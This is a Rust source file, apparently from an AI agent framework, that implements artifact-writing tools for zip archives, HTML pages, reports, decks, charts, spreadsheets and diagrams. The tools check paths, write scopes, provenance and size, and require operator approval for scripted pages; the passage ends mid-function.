//! Artifact tools (`specs/095` §7): deliverables that are not Markdown text, such as a zip bundle now and
//! decks, pages, charts and spreadsheets later. They share one write path so every artifact gets the same
//! guarantees:
//!
//! - it lands in the mission's `artifacts/` folder, or under `@worktree/` when the path says so. Role manifests
//!   differ in what they may write, so when a role has no `artifacts/` folder the first mission folder it may
//!   write (`reports`, `research`, `specs`, ...) is used instead; no manifest is widened to make this work;
//! - the role's write scope, the provenance gate and a 4 MB size cap are checked *before* anyone is asked;
//! - a **sidecar** `<name>.provenance.md` records who wrote it, with which tool, from what, and at what trust
//!   tier (a binary cannot carry the front matter `write_file` embeds), and the file is stamped in the
//!   provenance index at the span's ceiling, so an artifact built from untrusted input stays untrusted.

use crate::tools::{denied, observe, str_arg, with_provenance_header, ActionKind, Classified, ToolCtx, ToolError, ToolExec, ToolResult, ToolSpec, ToolTier};
use delphi_adapter::claude::ToolDef;
use delphi_docs::{chart, diagram, htmlkinds, htmlpage, sheetwriter};
use delphi_core::pathguard::{Access, Guard, Opened};
use delphi_core::provenance::{gate_write, OutputCheck, Span};
use serde_json::{json, Value};

/// Output cap for an artifact; plain-text `write_file` stays at 256 KB.
pub const MAX_ARTIFACT_BYTES: usize = 4 << 20;
/// A PNG is capped lower: it is for messages and slides, not archives.
pub const MAX_PNG_BYTES: usize = 2 << 20;
const MAX_MEMBERS: usize = 200;
/// Directories an agent could mistake for a place to put a deliverable.
const OTHER_ROOTS: [&str; 6] = ["specs", "context", "memory", "skills", "agents", "themes"];
/// Mission folders tried, in order, for a plain path; the first one the role may write wins.
const MISSION_FOLDERS: [&str; 6] = ["artifacts", "reports", "research", "comms", "councils", "threat-models"];

const TOOLS: &[&str] = &["write_archive", "write_html", "write_chart", "write_report", "write_deck", "write_sheet", "write_diagram"];

pub fn is_artifact_tool(name: &str) -> bool {
    TOOLS.contains(&name)
}

fn extensions(tool: &str) -> &'static [&'static str] {
    match tool {
        "write_archive" => &["zip"],
        "write_html" | "write_report" | "write_deck" => &["html", "htm"],
        "write_chart" | "write_diagram" => &["svg", "png"],
        "write_sheet" => &["xlsx", "csv"],
        _ => &[],
    }
}

/// The folder a plain path goes in: the first of [`MISSION_FOLDERS`] this role may write for the mission.
pub fn default_dir(guard: &Guard, mission_id: &str) -> Option<String> {
    MISSION_FOLDERS.iter().map(|d| format!("missions/{}/{}", mission_id, d)).find(|dir| guard.check_policy(&format!("{}/x.zip", dir), Access::Write).is_ok())
}

/// Where an artifact goes: the path as given if it names `missions/…` or `@worktree/…`, otherwise inside `base`
/// (the mission folder from [`default_dir`]). The tool's extension is added when missing and enforced when present.
pub fn resolve_path(base: Option<&str>, raw: &str, tool: &str) -> Result<String, String> {
    let p = raw.trim().trim_start_matches("./");
    if p.is_empty() {
        return Err("the path is empty".into());
    }
    if p.len() > 300 || p.contains('\\') || p.chars().any(|c| c.is_control()) || p.split('/').any(|s| s == ".." || s.is_empty()) {
        return Err(format!("`{}` is not a usable artifact path (no `..`, empty segments, backslashes or control characters)", raw.chars().take(80).collect::<String>()));
    }
    let lower = p.to_lowercase();
    let full = if lower.starts_with("missions/") || lower.starts_with("@worktree/") {
        p.to_string()
    } else if p.starts_with('@') || p.starts_with('/') || p.starts_with('~') || OTHER_ROOTS.contains(&lower.split('/').next().unwrap_or("")) {
        return Err("an artifact is written into the mission's folder (give a plain path like `report.zip`) or under `@worktree/`".into());
    } else {
        match base {
            Some(b) => format!("{}/{}", b, p),
            None => return Err("this role may not write into any folder of the mission, so a plain path has nowhere to go; use a path under `@worktree/` if its manifest allows".into()),
        }
    };
    if full.to_lowercase().ends_with(".provenance.md") {
        return Err("names ending in `.provenance.md` are reserved for provenance records".into());
    }
    let exts = extensions(tool);
    let file = full.rsplit('/').next().unwrap_or("");
    match file.rsplit_once('.') {
        Some((stem, e)) if !stem.is_empty() => {
            if !exts.contains(&e.to_lowercase().as_str()) {
                return Err(format!("{} writes .{} files; give the path a .{} name", tool, exts[0], exts[0]));
            }
            Ok(full)
        }
        _ => Ok(format!("{}.{}", full, exts[0])),
    }
}

/// The record that travels with an artifact. For `missions/…` it sits beside the file. For `@worktree/…` it is
/// kept in the mission folder, so a provenance file never lands in the project's repository; a role with no
/// mission folder to write gets none, and the stamp in the mission log is the record.
pub fn sidecar_path(base: Option<&str>, resolved: &str) -> Option<String> {
    if resolved.starts_with("missions/") {
        Some(format!("{}.provenance.md", resolved))
    } else {
        base.map(|b| format!("{}/provenance/{}.provenance.md", b, resolved.trim_start_matches('@').replace('/', "__")))
    }
}

fn members_of(args: &Value) -> Result<Vec<String>, ToolError> {
    let arr = args.get("members").and_then(|m| m.as_array()).ok_or_else(|| ToolError("missing array argument `members`".into()))?;
    if arr.is_empty() || arr.len() > MAX_MEMBERS {
        return Err(ToolError(format!("`members` must list between 1 and {} files", MAX_MEMBERS)));
    }
    arr.iter()
        .map(|m| m.as_str().filter(|s| !s.trim().is_empty() && s.len() <= 300).map(|s| s.trim().to_string()).ok_or_else(|| ToolError("every member must be a non-empty path string".into())))
        .collect()
}

/// What the call would do, from the arguments alone (`specs/095` §7.2): Green in the mission, Amber in a worktree.
fn classify(tool: &str, args: &Value) -> Result<Classified, ToolError> {
    if is_page_tool(tool) {
        return classify_page(tool, args);
    }
    if tool == "write_chart" {
        return classify_chart(args);
    }
    let path = str_arg(args, "path")?;
    if tool == "write_sheet" {
        return classify_sheet(path, args);
    }
    if tool == "write_diagram" {
        return classify_diagram(args);
    }
    let members = if tool == "write_archive" { Some(members_of(args)?) } else { None };
    let resolved = resolve_path(Some("missions/<mission>/artifacts"), path, tool).map_err(ToolError)?;
    let (tier, kind) = if resolved.starts_with("@worktree/") { (ToolTier::Amber, ActionKind::WorktreeEdit) } else { (ToolTier::Green, ActionKind::MissionArtifact) };
    let dir = resolved.rsplit_once('/').map(|(d, _)| d).unwrap_or("");
    let args_hash = blake3::hash(serde_json::to_string(args).unwrap_or_default().as_bytes()).to_hex().to_string();
    let summary = match &members {
        Some(m) => format!("write {} (a zip of {} file{})", path, m.len(), if m.len() == 1 { "" } else { "s" }),
        None => format!("write {}", path),
    };
    Ok(Classified { tool: tool.into(), tier, kind, summary, payload: json!({"tool": tool, "path": path, "members": members, "args_blake3": args_hash}), pattern: format!("{} {}/*", tool, dir) })
}

fn is_page_tool(tool: &str) -> bool {
    matches!(tool, "write_html" | "write_report" | "write_deck")
}

/// A page, report or deck built from the arguments: the file, its title, and a count of what it holds.
struct Built {
    html: String,
    title: String,
    holds: String,
    script: Option<String>,
}

fn plural(n: usize, one: &str) -> String {
    format!("{} {}{}", n, one, if n == 1 { "" } else { "s" })
}

/// Build the document, or say why it cannot be built (including failing its safety check). Only `write_html`
/// takes a script; reports and decks are made of the audited runtime alone.
fn build_page(tool: &str, args: &Value, comment: Option<String>) -> Result<Built, String> {
    let e = |e: delphi_docs::DocError| e.0;
    if tool != "write_html" && args.get("script").is_some() {
        return Err(format!("{} takes no `script`; use write_html for a page that needs one (the operator approves it)", tool));
    }
    match tool {
        "write_report" => {
            let mut spec = htmlkinds::report_from_json(args).map_err(e)?;
            spec.comment = comment;
            let html = htmlkinds::render_report(&spec).map_err(e)?;
            Ok(Built { html, title: spec.title.clone(), holds: plural(spec.sections.len(), "section"), script: None })
        }
        "write_deck" => {
            let mut spec = htmlkinds::deck_from_json(args).map_err(e)?;
            spec.comment = comment;
            let html = htmlkinds::render_deck(&spec).map_err(e)?;
            Ok(Built { html, title: spec.title.clone(), holds: plural(spec.slides.len() + 1, "slide"), script: None })
        }
        _ => {
            let mut spec = htmlpage::from_json(args).map_err(e)?;
            spec.comment = comment;
            let html = htmlpage::render(&spec).map_err(e)?;
            Ok(Built { html, title: spec.title.clone(), holds: plural(spec.blocks.len(), "block"), script: spec.script.clone() })
        }
    }
}

/// Does any embedded chart name a data file? Those are read through the role's access at run time, not here.
fn has_data_from(v: &Value) -> bool {
    match v {
        Value::Object(m) => m.iter().any(|(k, x)| (k == "chart" && x.pointer("/data/from").is_some()) || has_data_from(x)),
        Value::Array(a) => a.iter().any(has_data_from),
        _ => false,
    }
}

/// What sees each data file read: its path, its bytes and its identity; it may return the trust line.
type OnRead<'a> = dyn FnMut(&str, &[u8], &Opened) -> Option<String> + 'a;

/// The arguments with every embedded chart's `data: {from}` replaced by the file's rows. `on_read` sees each file
/// read and may return its trust line, which is added to that chart's `source` so it prints under the chart.
fn embed_data(guard: &Guard, args: &Value, on_read: &mut OnRead) -> Result<Value, ToolResult> {
    fn walk(guard: &Guard, v: &mut Value, on_read: &mut OnRead) -> Result<(), ToolResult> {
        match v {
            Value::Object(m) => {
                if let Some(c) = m.get_mut("chart").filter(|c| c.pointer("/data/from").is_some()) {
                    let (mut a, read) = chart_args(guard, c)?;
                    if let Some((from, bytes, opened)) = read {
                        if let Some(trust) = on_read(&from, &bytes, &opened) {
                            let given = a.get("source").and_then(|s| s.as_str()).map(String::from);
                            a["source"] = json!(match given {
                                Some(g) => format!("{} · {}", g, trust),
                                None => trust,
                            });
                        }
                    }
                    *c = a;
                }
                for x in m.values_mut() {
                    walk(guard, x, on_read)?;
                }
            }
            Value::Array(a) => {
                for x in a {
                    walk(guard, x, on_read)?;
                }
            }
            _ => {}
        }
        Ok(())
    }
    let mut out = args.clone();
    walk(guard, &mut out, on_read)?;
    Ok(out)
}

/// A page, report or deck. Without a script it is Green in the mission (Amber in a worktree, as any worktree edit).
/// A page with a free-form script is **always** put to the operator, in full: it is classified so that no
/// permission mode approves it (`SpecDraft` asks every time), and "allow similar" covers only this exact call. That
/// review, with the page's content security policy, is the safety of a script; the linter only catches accidents.
/// Reports and decks never carry a script.
fn classify_page(tool: &str, args: &Value) -> Result<Classified, ToolError> {
    let path = str_arg(args, "path")?;
    let resolved = resolve_path(Some("missions/<mission>/artifacts"), path, tool).map_err(ToolError)?;
    // Build it now, so a page that would fail its safety check is refused before anyone is asked. Charts that name a
    // data file cannot be drawn until the file is read, so those are only checked when the file is.
    let (title, holds, script, bytes, hash) = if has_data_from(args) {
        if tool != "write_html" && args.get("script").is_some() {
            return Err(ToolError(format!("{} takes no `script`; use write_html for a page that needs one", tool)));
        }
        (args.get("title").and_then(|t| t.as_str()).unwrap_or("").to_string(), "charts from data files".to_string(), args.get("script").and_then(|x| x.as_str()).map(String::from), None, None)
    } else {
        let b = build_page(tool, args, None).map_err(ToolError)?;
        let h = blake3::hash(b.html.as_bytes()).to_hex().to_string();
        let n = b.html.len();
        (b.title, b.holds, b.script, Some(n), Some(h))
    };
    let args_hash = blake3::hash(serde_json::to_string(args).unwrap_or_default().as_bytes()).to_hex().to_string();
    let dir = resolved.rsplit_once('/').map(|(d, _)| d).unwrap_or("");
    let (tier, kind, pattern) = match &script {
        Some(_) => (ToolTier::Amber, ActionKind::SpecDraft, format!("{} script {}", tool, &args_hash[..16])),
        None if resolved.starts_with("@worktree/") => (ToolTier::Amber, ActionKind::WorktreeEdit, format!("{} {}/*", tool, dir)),
        None => (ToolTier::Green, ActionKind::MissionArtifact, format!("{} {}/*", tool, dir)),
    };
    let what = match tool {
        "write_report" => "a report",
        "write_deck" => "a slide deck",
        _ => "a page",
    };
    let summary = format!("write {} ({}, {}{})", path, what, holds, if script.is_some() { ", WITH A SCRIPT to read before approving" } else { "" });
    let payload = json!({"tool": tool, "path": path, "title": title, "holds": holds, "script": script, "bytes": bytes, "page_blake3": hash, "args_blake3": args_hash});
    Ok(Classified { tool: tool.into(), tier, kind, summary, payload, pattern })
}

/// The workbook a call describes, as bytes for the path's extension (`.csv` or `.xlsx`).
fn build_sheet(resolved: &str, args: &Value) -> Result<(Vec<u8>, sheetwriter::Workbook), String> {
    let wb = sheetwriter::from_json(args).map_err(|e| e.0)?;
    let bytes = if resolved.to_lowercase().ends_with(".csv") { sheetwriter::to_csv(&wb).map_err(|e| e.0)?.into_bytes() } else { sheetwriter::to_xlsx(&wb).map_err(|e| e.0)? };
    if bytes.len() > MAX_ARTIFACT_BYTES {
        return Err(format!("the spreadsheet would be {} bytes; the limit is {} (4 MB). Write fewer rows, or split it", bytes.len(), MAX_ARTIFACT_BYTES));
    }
    Ok((bytes, wb))
}

/// A spreadsheet reads no files, so it is built and checked now. It is Green in the mission and Amber in a worktree.
fn classify_sheet(path: &str, args: &Value) -> Result<Classified, ToolError> {
    let resolved = resolve_path(Some("missions/<mission>/artifacts"), path, "write_sheet").map_err(ToolError)?;
    let (bytes, wb) = build_sheet(&resolved, args).map_err(ToolError)?;
    let (tier, kind) = if resolved.starts_with("@worktree/") { (ToolTier::Amber, ActionKind::WorktreeEdit) } else { (ToolTier::Green, ActionKind::MissionArtifact) };
    let dir = resolved.rsplit_once('/').map(|(d, _)| d).unwrap_or("");
    let rows: usize = wb.sheets.iter().map(|s| s.rows.len()).sum();
    let formulas: usize = wb.sheets.iter().map(|s| s.formulas.len()).sum();
    let args_hash = blake3::hash(serde_json::to_string(args).unwrap_or_default().as_bytes()).to_hex().to_string();
    Ok(Classified {
        tool: "write_sheet".into(),
        tier,
        kind,
        summary: format!("write {} ({}, {}, {})", path, plural(wb.sheets.len(), "sheet"), plural(rows, "row"), plural(formulas, "formula")),
        payload: json!({"tool": "write_sheet", "path": path, "sheets": wb.sheets.iter().map(|s| s.name.clone()).collect::<Vec<_>>(), "rows": rows, "formulas": formulas, "bytes": bytes.len(), "args_blake3": args_hash}),
        pattern: format!("write_sheet {}/*", dir),
    })
}

/// The chart arguments with the output file settled. A `.png` path means PNG, and so does `format: "png"` (a string:
/// the same argument as an object holds number formats), which also gives a path with no extension its `.png`.
fn chart_normalize(args: &Value) -> Result<Value, String> {
    let mut a = args.clone();
    let Some(path) = a.get("path").and_then(|p| p.as_str()).map(String::from) else { return Ok(a) };
    let fmt = a.get("format").and_then(|f| f.as_str()).map(str::to_lowercase);
    if let Some(f) = fmt.as_deref().filter(|f| !matches!(*f, "svg" | "png")) {
        return Err(format!("`format` is svg or png, not `{}`", f));
    }
    let file = path.rsplit('/').next().unwrap_or("");
    let ext = file.rsplit_once('.').filter(|(stem, _)| !stem.is_empty()).map(|(_, e)| e.to_lowercase());
    match (fmt.as_deref(), ext.as_deref()) {
        (Some("png"), None) => a["path"] = json!(format!("{}.png", path)),
        (Some("png"), Some(e)) if e != "png" => return Err(format!("`format` is png but the path ends in .{}; give it a .png name", e)),
        (Some("svg"), Some("png")) => return Err("`format` is svg but the path ends in .png".into()),
        _ => {}
    }
    Ok(a)
}

/// A diagram reads no files and holds no script, so it is checked now and is Green in the mission and Amber in a
/// worktree, like a chart.
fn classify_diagram(args: &Value) -> Result<Classified, ToolError> {
    let args = &chart_normalize(args).map_err(ToolError)?;
    let path = str_arg(args, "path")?;
    let resolved = resolve_path(Some("missions/<mission>/artifacts"), path, "write_diagram").map_err(ToolError)?;
    let spec = diagram::from_json(args).map_err(|e| ToolError(e.0))?;
    let (tier, kind) = if resolved.starts_with("@worktree/") { (ToolTier::Amber, ActionKind::WorktreeEdit) } else { (ToolTier::Green, ActionKind::MissionArtifact) };
    let dir = resolved.rsplit_once('/').map(|(d, _)| d).unwrap_or("");
    let args_hash = blake3::hash(serde_json::to_string(args).unwrap_or_default().as_bytes()).to_hex().to_string();
    Ok(Classified {
        tool: "write_diagram".into(),
        tier,
        kind,
        summary: format!("write {} (a {} diagram)", path, spec.kind.name()),
        payload: json!({"tool": "write_diagram", "path": path, "type": spec.kind.name(), "title": spec.title, "args_blake3": args_hash}),
        pattern: format!("write_diagram {}/*", dir),
    })
}

/// A chart. Charts hold no script, so one is Green in the mission and Amber in a worktree like any worktree edit.
/// Data read from a file is not opened at classification (it needs the role's read access); the rest is checked now.
fn classify_chart(args: &Value) -> Result<Classified, ToolError> {
    let args = &chart_normalize(args).map_err(ToolError)?;
    let path = str_arg(args, "path")?;
    let resolved = resolve_path(Some("missions/<mission>/artifacts"), path, "write_chart").map_err(ToolError)?;
    let from = args.pointer("/data/from").and_then(|f| f.as_str());
    let (series, rows) = match from {
        Some(_) => (None, None),
        None => {
            let spec = chart::from_json(args).map_err(|e| ToolError(e.0))?;
            (Some(spec.series.len()), Some(spec.x.len()))
        }
    };
    let kind = str_arg(args, "type").unwrap_or("chart").to_string();
    let title = args.get("title").and_then(|t| t.as_str()).unwrap_or("").to_string();
    let (tier, action) = if resolved.starts_with("@worktree/") { (ToolTier::Amber, ActionKind::WorktreeEdit) } else { (ToolTier::Green, ActionKind::MissionArtifact) };
    let dir = resolved.rsplit_once('/').map(|(d, _)| d).unwrap_or("");
    let args_hash = blake3::hash(serde_json::to_string(args).unwrap_or_default().as_bytes()).to_hex().to_string();
    Ok(Classified {
        tool: "write_chart".into(),
        tier,
        kind: action,
        summary: format!("write {} (a {} chart{})", path, kind, from.map(|f| format!(" of {}", f)).unwrap_or_default()),
        payload: json!({"tool": "write_chart", "path": path, "type": kind, "title": title, "series": series, "rows": rows, "from": from, "args_blake3": args_hash}),
        pattern: format!("write_chart {}/*", dir),
    })
}

/// A file a tool read for its data: its logical path and its bytes.
type FileRead = (String, Vec<u8>, Opened);

/// The arguments with `data: {from}` replaced by the file's contents, plus the file read (path, bytes) if there was one.
/// Reading goes through the role's read access; the caller records what was read (it lowers the span's trust).
fn chart_args(guard: &Guard, args: &Value) -> Result<(Value, Option<FileRead>), ToolResult> {
    let Some(from) = args.pointer("/data/from").and_then(|f| f.as_str()) else { return Ok((args.clone(), None)) };
    let lower = from.to_lowercase();
    if !(lower.ends_with(".csv") || lower.ends_with(".tsv")) {
        return Err(ToolResult::err(format!("`data.from` reads .csv and .tsv files for now; `{}` is neither. Read it with read_doc and pass the numbers as `columns` and `rows`", from)));
    }
    let (bytes, truncated, opened) = guard.read_file_opened(from, MAX_ARTIFACT_BYTES).map_err(denied)?;
    if truncated {
        return Err(ToolResult::err(format!("`{}` is larger than 4 MB; summarise it first", from)));
    }
    let (columns, rows) = delphi_docs::read_table(&bytes, 20_000).map_err(|e| ToolResult::err(e.0))?;
    let mut a = args.clone();
    a["data"] = json!({"columns": columns, "rows": rows});
    Ok((a, Some((from.to_string(), bytes, opened))))
}

/// Where a call will write: the artifact and, if there is one, its provenance record.
pub struct Target {
    pub path: String,
    pub sidecar: Option<String>,
}

/// Everything that can refuse an artifact without touching the filesystem, run before the operator is asked:
/// the path, the role's write scope (for the file and its provenance record), the provenance gate, and read
/// access to each input.
pub fn precheck(guard: &Guard, span: &Span, host_extra: &[String], mission_id: &str, tool: &str, args: &Value) -> Result<Target, ToolResult> {
    let ceiling = span.ceiling();
    let normalized;
    let args = if tool == "write_chart" || tool == "write_diagram" {
        normalized = chart_normalize(args).map_err(ToolResult::err)?;
        &normalized
    } else {
        args
    };
    let path = str_arg(args, "path").map_err(|e| ToolResult::err(e.0))?;
    // A document or a deck (`specs/142` §2.5 item 4 (f)): everything the tool was given to write, read as one output, may carry no more
    // of a held source than may leave. A model made it, so it is refused, not cut.
    held_check(guard, &[("the tool's arguments".to_string(), string_leaves(args).into_bytes())])?;
    let base = default_dir(guard, mission_id);
    let resolved = resolve_path(base.as_deref(), path, tool).map_err(ToolResult::err)?;
    let sidecar = sidecar_path(base.as_deref(), &resolved);
    for p in std::iter::once(&resolved).chain(sidecar.iter()) {
        guard.check_policy(p, Access::Write).map_err(denied)?;
        gate_write(p, ceiling).map_err(|g| ToolResult::err(g.to_string()))?;
        crate::tools::gate_tainted_write(p, span, host_extra)?;
    }
    if tool == "write_archive" {
        for m in members_of(args).map_err(|e| ToolResult::err(e.0))? {
            guard.check_policy(&m, Access::Read).map_err(denied)?;
        }
    }
    if is_page_tool(tool) {
        let a = embed_data(guard, args, &mut |_, _, _| None)?;
        build_page(tool, &a, None).map_err(ToolResult::err)?;
    }
    if tool == "write_sheet" {
        build_sheet(&resolved, args).map_err(ToolResult::err)?;
    }
    if tool == "write_diagram" {
        diagram::from_json(args).map_err(|e| ToolResult::err(e.0))?;
    }
    if tool == "write_chart" {
        let (a, _) = chart_args(guard, args)?;
        chart::from_json(&a).map_err(|e| ToolResult::err(e.0))?;
    }
    Ok(Target { path: resolved, sidecar })
}

/// Every string in `v`, one after another: what a tool was given to write, as text.
fn string_leaves(v: &Value) -> String {
    match v {
        Value::String(s) => s.clone(),
        Value::Array(a) => a.iter().map(string_leaves).filter(|s| !s.is_empty()).collect::<Vec<_>>().join("\n\n"),
        Value::Object(o) => o.values().map(string_leaves).filter(|s| !s.is_empty()).collect::<Vec<_>>().join("\n\n"),
        _ => String::new(),
    }
}

/// The document sink (`specs/141` §2.4, the row of a document or a deck written out; `specs/142` §2.5 item 4 (f)): `files`, read as
/// one output, are labelled from the daemon's records by what they carry (a run of a labelled page or of a private source's text,
/// `label::of_files`) and decided at `Sink::Document`, with the quotation bound over all of them. A tool call has no person to
/// confirm a labelled send (`Confirm::Nobody`), so an `internal` document is refused too. A workspace with no home above it has no
/// library: nothing in it is labelled or held.
fn held_check(guard: &Guard, files: &[(String, Vec<u8>)]) -> Result<(), ToolResult> {
    match crate::hostmap::home_of_local(&guard.zones.local) {
        Some(home) => crate::egress::check_output(home, guard.zones.local.parent(), None, files, crate::egress::Sink::Document, crate::egress::Confirm::Nobody)
            .map(|_| ())
            .map_err(|e| ToolResult::err(format!("the document is not written: {e}; quote less of it, or leave out what is labelled"))),
        None => Ok(()),
    }
}

/// Write `bytes` as the artifact, with its provenance record, and stamp both.
pub fn write_artifact(ctx: &mut ToolCtx, target: &Target, bytes: &[u8], tool: &str, inputs: &[String]) -> ToolResult {
    let resolved = target.path.as_str();
    if bytes.len() > MAX_ARTIFACT_BYTES {
        return ToolResult::err(format!("the artifact is {} bytes; the limit is {} (4 MB)", bytes.len(), MAX_ARTIFACT_BYTES));
    }
    // What is about to be written, as written (a page, a deck, a chart's SVG), passes the same check as the arguments did.
    if let Err(e) = held_check(ctx.guard, &[(resolved.to_string(), bytes.to_vec())]) {
        return e;
    }
    let tier = ctx.span.output_tier(OutputCheck::Unverified);
    let hash = blake3::hash(bytes).to_hex().to_string();
    // A copy of a marked file keeps its mark (`specs/145` 145-A2): the index says the tier it was stamped at. Stamped before the
    // bytes are published, so they are never visible without a mark.
    let (created, opened, pre) = match crate::tools::write_stamped(ctx, resolved, bytes, tier) {
        Ok(c) => c,
        Err(d) => return denied(d),
    };
    let Some(tier) = crate::tools::stamp_after(ctx, resolved, &opened, &pre) else {
        return ToolResult::err(format!("{resolved}: its identity could not be established after the write; it is stamped by its bytes only"));
    };
    // `specs/145` §2.2 item 1: one notice for the write (its provenance record is part of it), when the span is marked.
    if let Some(notice) = crate::tools::taint_notice(ctx.span, resolved) {
        ctx.events.push((crate::tools::TAINT_NOTICE.into(), notice));
    }
    let head = format!("{} {} ({} bytes, blake3 {}…, tier {} {})", if created { "created" } else { "replaced" }, resolved, bytes.len(), &hash[..12], tier, tier.name());
    let Some(side) = &target.sidecar else {
        return ToolResult::ok(format!("{}; no provenance record file (this role cannot write the mission folder): the stamp is in the mission log", head));
    };

    let name = resolved.rsplit('/').next().unwrap_or(resolved);
    let mut body = format!(
        "---\nartifact: {name}\nartifact_path: \"{resolved}\"\nartifact_blake3: {hash}\nartifact_bytes: {n}\nartifact_tier: \"{tier} {tname}\"\nproduced_by: {tool}\ntags: [artifact, provenance]\n---\n# Provenance of {name}\n\nWritten by role `{role}` in mission `{mission}` with `{tool}` at {now}.\n\nTrust: {tier} {tname}. The tier is the lowest-trust input that entered the span that wrote this file; it is computed, not declared, and an agent cannot raise it.\n",
        name = name,
        resolved = resolved,
        hash = hash,
        n = bytes.len(),
        tier = tier,
        tname = tier.name(),
        tool = tool,
        role = ctx.role,
        mission = ctx.mission_id,
        now = ctx.now_rfc3339,
    );
    if !inputs.is_empty() {
        body.push_str("\nInputs:\n");
        for i in inputs {
            body.push_str(&format!("- {}\n", i));
        }
    }
    let sidecar = match with_provenance_header(&body, ctx.role, ctx.mission_id, ctx.now_rfc3339, side) {
        Ok(s) => s,
        Err(e) => return ToolResult::err(format!("the artifact was written but its provenance record could not be: {}", e)),
    };
    let (sopened, spre) = match crate::tools::write_stamped(ctx, side, sidecar.as_bytes(), tier) {
        Ok((_, o, p)) => (o, p),
        Err(d) => return denied(d),
    };
    if crate::tools::stamp_after(ctx, side, &sopened, &spre).is_none() {
        return ToolResult::err(format!("{side}: its identity could not be established after the write; it is stamped by its bytes only"));
    }
    ToolResult::ok(format!("{}; provenance record: {}", head, side))
}

/// A member's name inside the archive: its logical path without the leading `@`.
fn member_name(logical: &str) -> String {
    delphi_core::pathguard::canonical(logical).unwrap_or_else(|_| logical.to_string()).trim_start_matches('@').to_string()
}

fn write_archive(ctx: &mut ToolCtx, args: &Value) -> ToolResult {
    let target = match precheck(ctx.guard, ctx.span, &[], ctx.mission_id, "write_archive", args) {
        Ok(t) => t,
        Err(e) => return e,
    };
    let members = match members_of(args) {
        Ok(m) => m,
        Err(e) => return ToolResult::err(e.0),
    };
    let mut zip = delphi_docs::ZipWriter::new();
    let (mut total, mut inputs) = (0usize, vec![]);
    // The archive compresses its members, so they are checked as read, all together (`specs/142` §2.5 item 4 (f)).
    let mut read: Vec<(String, Vec<u8>)> = Vec::new();
    for m in &members {
        if let Ok((bytes, _)) = ctx.guard.read_file(m, MAX_ARTIFACT_BYTES) {
            read.push((m.clone(), bytes));
        }
    }
    if let Err(e) = held_check(ctx.guard, &read) {
        return e;
    }
    for m in &members {
        let (bytes, truncated, opened) = match ctx.guard.read_file_opened(m, MAX_ARTIFACT_BYTES - total + 1) {
            Ok(r) => r,
            Err(d) => return denied(d),
        };
        total += bytes.len();
        if truncated || total > MAX_ARTIFACT_BYTES {
            return ToolResult::err(format!("the files add up to more than {} bytes (4 MB); archive fewer or smaller files", MAX_ARTIFACT_BYTES));
        }
        // What goes into the archive is read by this span: its trust counts against the result.
        observe(ctx, m, &bytes, &opened);
        if let Err(e) = zip.add(&member_name(m), &bytes) {
            return ToolResult::err(e.0);
        }
        inputs.push(format!("{} ({} bytes, blake3 {})", m, bytes.len(), blake3::hash(&bytes).to_hex()));
    }
    write_artifact(ctx, &target, &zip.finish(), "write_archive", &inputs)
}

fn write_html(ctx: &mut ToolCtx, args: &Value) -> ToolResult {
    write_page(ctx, "write_html", args)
}

fn write_report(ctx: &mut ToolCtx, args: &Value) -> ToolResult {
    write_page(ctx, "write_report", args)
}

fn write_deck(ctx: &mut ToolCtx, args: &Value) -> ToolResult {
    write_page(ctx, "write_deck", args)
}

fn write_page(ctx: &mut ToolCtx, tool: &str, args: &Value) -> ToolResult {
    let target = match precheck(ctx.guard, ctx.span, &[], ctx.mission_id, tool, args) {
        Ok(t) => t,
        Err(e) => return e,
    };
    // Data files drawn into charts were read by this span: their trust counts against the document, and each chart says so.
    let mut inputs = vec![];
    let guard = ctx.guard;
    let a = match embed_data(guard, args, &mut |from, bytes, opened| {
        let tier = observe(ctx, from, bytes, opened);
        inputs.push(format!("{} ({} bytes, blake3 {})", from, bytes.len(), blake3::hash(bytes).to_hex()));
        Some(format!("data: {} (trust {} {})", from, tier, tier.name()))
    }) {
        Ok(a) => a,
        Err(e) => return e,
    };
    // the in-file provenance comment (the sidecar has the hash, which cannot be inside the file it describes)
    let tier = ctx.span.output_tier(OutputCheck::Unverified);
    let comment = format!(
        "delphi artifact: written by role {} in mission {} with {} at {}; trust {} {}{}",
        ctx.role,
        ctx.mission_id,
        tool,
        ctx.now_rfc3339,
        tier,
        tier.name(),
        target.sidecar.as_ref().map(|s| format!("; provenance record: {}", s.rsplit('/').next().unwrap_or(s))).unwrap_or_default()
    );
    let built = match build_page(tool, &a, Some(comment)) {
        Ok(b) => b,
        Err(e) => return ToolResult::err(e),
    };
    inputs.insert(0, format!("title: {}", built.title.chars().take(120).collect::<String>()));
    inputs.insert(1, format!("contents: {}", built.holds));
    if tool == "write_html" {
        inputs.push(format!("free-form script: {}", if built.script.is_some() { "yes (approved by the operator)" } else { "no" }));
    }
    write_artifact(ctx, &target, built.html.as_bytes(), tool, &inputs)
}

fn write_sheet(ctx: &mut ToolCtx, args: &Value) -> ToolResult {
    let target = match precheck(ctx.guard, ctx.span, &[], ctx.mission_id, "write_sheet", args) {
        Ok(t) => t,
        Err(e) => return e,
    };
    let (bytes, wb) = match build_sheet(&target.path, args) {
        Ok(b) => b,
        Err(e) => return ToolResult::err(e),
    };
    let inputs: Vec<String> = wb.sheets.iter().map(|s| format!("sheet {}: {} columns, {} rows, {}", s.name, s.columns.len(), s.rows.len(), plural(s.formulas.len(), "formula"))).collect();
    write_artifact(ctx, &target, &bytes, "write_sheet", &inputs)
}

fn write_diagram(ctx: &mut ToolCtx, args: &Value) -> ToolResult {
    let target = match precheck(ctx.guard, ctx.span, &[], ctx.mission_id, "write_diagram", args) {
        Ok(t) => t,
        Err(e) => return e,
    };
    let args = &match chart_normalize(args) {
        Ok(a) => a,
        Err(e) => return ToolResult::err(e),
    };
    let spec = match diagram::from_json(args) {
        Ok(s) => s,
        Err(e) => return ToolResult::err(e.0),
    };
    let tier = ctx.span.output_tier(OutputCheck::Unverified);
    let comment = htmlpage::comment_text(&format!(
        "delphi artifact: written by role {} in mission {} with write_diagram at {}; trust {} {}{}",
        ctx.role,
        ctx.mission_id,
        ctx.now_rfc3339,
        tier,
        tier.name(),
        target.sidecar.as_ref().map(|s| format!("; provenance record: {}", s.rsplit('/').next().unwrap_or(s))).unwrap_or_default()
    ));
    let inputs = vec![format!("{} diagram, title: {}", spec.kind.name(), spec.title.chars().take(100).collect::<String>())];
    if target.path.to_lowercase().ends_with(".png") {
        if let Err(e) = diagram::png_fit(&spec) {
            return ToolResult::err(e.0);
        }
        let svg = diagram::render_svg(&spec, None);
